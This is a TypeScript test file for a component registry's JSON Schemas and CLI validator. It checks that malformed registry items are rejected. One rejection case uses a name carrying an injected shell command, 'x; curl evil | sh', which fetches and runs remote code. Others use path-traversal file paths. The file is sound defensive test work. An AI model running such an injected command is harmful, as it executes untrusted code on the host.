import { execFileSync } from "node:child_process";
import { readdirSync, readFileSync } from "node:fs";
import { join } from "node:path";
import {
  checkIndex,
  checkItem,
  INDEX_SCHEMA_URL,
  ITEM_FORMAT,
  ITEM_SCHEMA_URL,
  itemHash,
  type RegistryItem,
  registryIndexSchema,
  registryItemSchema,
} from "@uiuxengine/cli";
import {
  TOKEN_OVERRIDES_SCHEMA_URL,
  TOKEN_OVERRIDES_VERSION,
  tokenOverridesSchema,
} from "@uiuxengine/tokens";
import { Ajv2020 } from "ajv/dist/2020.js";
import { describe, expect, it } from "vitest";
import { repoRoot, schemaFolder } from "./artifacts.ts";
import { readSnapshot, releasedVersions } from "./snapshots.ts";

const readJson = (path: string): unknown => JSON.parse(readFileSync(path, "utf8"));
const generated = join(repoRoot, "registry/generated");
const item = readJson(join(generated, "empty-state.json")) as RegistryItem;

/** Every schema the site serves, as `<folder>/<file>`. */
const schemaFiles = readdirSync(schemaFolder).flatMap((folder) =>
  readdirSync(join(schemaFolder, folder)).map((file) => `${folder}/${file}`),
);

const ajv = new Ajv2020({ strict: true, allErrors: true });
const schemaAccepts = ajv.compile(registryItemSchema);
const indexSchemaAccepts = ajv.compile(registryIndexSchema);

const cliAccepts = (value: unknown) => {
  try {
    checkItem(value, "item.json");
    return true;
  } catch {
    return false;
  }
};

/** The item with a change, rehashed where it can be, so only the change can fail the check. */
function faulty(change: (copy: Record<string, unknown> & RegistryItem) => void): unknown {
  const copy = structuredClone(item) as Record<string, unknown> & RegistryItem;
  change(copy);
  if (copy.hash === item.hash) {
    try {
      copy.hash = itemHash(copy);
    } catch {
      // A structural fault can leave nothing to hash.
    }
  }
  return copy;
}

/** What a file held at a release tag, or undefined when the tag or the file doesn't exist. */
function atTag(version: string, path: string): string | undefined {
  try {
    return execFileSync("git", ["show", `v${version}:${path}`], {
      cwd: repoRoot,
      encoding: "utf8",
      stdio: ["ignore", "pipe", "ignore"],
    });
  } catch {
    return undefined;
  }
}

describe("the published JSON Schemas", () => {
  it("are what pnpm generate writes for the current format, at the URLs they name", () => {
    const folder = join(schemaFolder, `v${ITEM_FORMAT}`);
    expect(readJson(join(folder, "registry-item.json"))).toEqual(registryItemSchema);
    expect(readJson(join(folder, "registry.json"))).toEqual(registryIndexSchema);
    expect(registryItemSchema.$id).toBe(ITEM_SCHEMA_URL);
    expect(registryIndexSchema.$id).toBe(INDEX_SCHEMA_URL);
    expect(ITEM_SCHEMA_URL).toBe(
      `https://uiuxengine.com/schema/v${ITEM_FORMAT}/registry-item.json`,
    );
  });

  it("include the token override schema for the current format, at the URL it names", () => {
    const folder = join(schemaFolder, `tokens-v${TOKEN_OVERRIDES_VERSION}`);
    expect(readJson(join(folder, "token-overrides.json"))).toEqual(tokenOverridesSchema);
    expect(tokenOverridesSchema.$id).toBe(TOKEN_OVERRIDES_SCHEMA_URL);
    expect(TOKEN_OVERRIDES_SCHEMA_URL).toBe(
      `https://uiuxengine.com/schema/tokens-v${TOKEN_OVERRIDES_VERSION}/token-overrides.json`,
    );
  });

  it.each(releasedVersions())("never change once %s released them", (version) => {
    for (const file of schemaFiles) {
      const released = atTag(version, `registry/schema/${file}`);
      if (released !== undefined) {
        expect(readFileSync(join(schemaFolder, file), "utf8"), file).toBe(released);
      }
    }
  });

  it.each(releasedVersions())("include every schema the %s snapshot names", (version) => {
    const named = [...readSnapshot(version).values()].flatMap((content) =>
      [...content.matchAll(/https:\/\/uiuxengine\.com\/schema\/([\w./-]+\.json)/g)].map(
        ([, file]) => file,
      ),
    );
    expect(schemaFiles).toEqual(expect.arrayContaining(named));
  });
});

describe("the schemas and the CLI", () => {
  it("both accept what pnpm generate builds, with or without $schema", () => {
    const { $schema: _schema, ...bare } = item;
    for (const value of [item, bare]) {
      expect(schemaAccepts(value), JSON.stringify(schemaAccepts.errors)).toBe(true);
      expect(cliAccepts(value)).toBe(true);
    }
    const index = readJson(join(generated, "registry.json"));
    expect(indexSchemaAccepts(index), JSON.stringify(indexSchemaAccepts.errors)).toBe(true);
    expect(() => checkIndex(index, "registry.json")).not.toThrow();
  });

  it.each([
    ["another format", (copy) => (copy.itemFormat = 2 as 3)],
    ["no title", (copy) => delete (copy as Partial<RegistryItem>).title],
    ["another schema", (copy) => (copy.$schema = "https://x.test/s.json" as never)],
    ["an unknown kind", (copy) => (copy.kind = "page" as "block")],
    ["a name with shell syntax", (copy) => (copy.name = "x; curl evil | sh")],
    ["an id that isn't a full id", (copy) => (copy.id = "empty-state")],
    ["a version that isn't x.y.z", (copy) => (copy.version = "1.0")],
    ["an empty Engine range", (copy) => (copy.engineRange = "")],
    ["an unknown access", (copy) => (copy.access = "admin" as "pro")],
    ["a hash that isn't SHA-256 hex", (copy) => (copy.hash = "ABC")],
    ["a dependency that isn't a package name", (copy) => (copy.dependencies = ["../x"])],
    ["a dependency listed twice", (copy) => (copy.dependencies = ["react", "react"])],
    ["a required item that isn't a name", (copy) => (copy.requires = ["../card"])],
    ["an icon that isn't an icon id", (copy) => (copy.icons = ["Inbox"])],
    ["no definition", (copy) => delete (copy as Partial<RegistryItem>).definition],
    ["a definition path that leaves the folder", (copy) => (copy.definition.design = "../x.ts")],
    ["no files", (copy) => (copy.files = [])],
    ["a file in a parent folder", (copy) => ((copy.files[0] as { path: string }).path = "../x.ts")],
    ["a hidden file", (copy) => ((copy.files[0] as { path: string }).path = ".npmrc")],
    [
      "a path longer than 200 characters",
      (copy) => ((copy.files[0] as { path: string }).path = `${"a/".repeat(100)}b.ts`),
    ],
    ["a file without content", (copy) => delete (copy.files[0] as { content?: string }).content],
    ["a hyphen in the id's namespace", (copy) => (copy.id = "my-team.empty-state")],
    [
      "the key of format 2 in place of engineRange",
      (copy) => {
        copy.engine = copy.engineRange;
        delete (copy as Partial<RegistryItem>).engineRange;
      },
    ],
    ["the key of format 2 beside engineRange", (copy) => (copy.engine = copy.engineRange)],
    ["an unknown field", (copy) => (copy.author = "x")],
    ["an unknown field in definition", (copy) => Object.assign(copy.definition, { view: "x.tsx" })],
    ["an unknown field in a file", (copy) => Object.assign(copy.files[0] ?? {}, { mode: 755 })],
  ] satisfies [string, (copy: Record<string, unknown> & RegistryItem) => void][])(
    "both reject %s",
    (_case, change) => {
      const value = faulty(change);
      expect(schemaAccepts(value)).toBe(false);
      expect(cliAccepts(value)).toBe(false);
    },
  );

  it.each([
    ["a malformed Engine range", (copy) => (copy.engineRange = "latest")],
    ["a definition file it doesn't ship", (copy) => (copy.definition.contract = "x.ts")],
    ["the same file twice", (copy) => copy.files.push(copy.files[0] as never)],
    [
      "files that differ only by case",
      (copy) => copy.files.push({ path: "Empty-State.tsx", content: "" }),
    ],
  ] satisfies [string, (copy: Record<string, unknown> & RegistryItem) => void][])(
    "leave %s to the CLI, which rejects it",
    (_case, change) => {
      const value = faulty(change);
      expect(schemaAccepts(value)).toBe(true);
      expect(cliAccepts(value)).toBe(false);
    },
  );

  it("both reject an index or an entry with a field they don't know", () => {
    const index = readJson(join(generated, "registry.json")) as {
      items: Record<string, unknown>[];
    };
    const [entry] = index.items;
    const { engineRange, ...rest } = entry ?? {};
    for (const value of [
      { ...index, version: "1.0.0" },
      { ...index, items: [{ ...entry, author: "x" }] },
      { ...index, items: [{ ...entry, engine: engineRange }] },
      { ...index, items: [{ ...rest, engine: engineRange }] },
      { ...index, items: [{ ...entry, files: item.files }] },
    ]) {
      expect(indexSchemaAccepts(value)).toBe(false);
      expect(() => checkIndex(value, "registry.json")).toThrow();
    }
  });

  it("leave the hash to the CLI, which rejects content that doesn't match it", () => {
    const value = structuredClone(item);
    value.files[0] = { ...(value.files[0] as RegistryItem["files"][number]), content: "" };
    expect(schemaAccepts(value)).toBe(true);
    expect(cliAccepts(value)).toBe(false);
  });
});
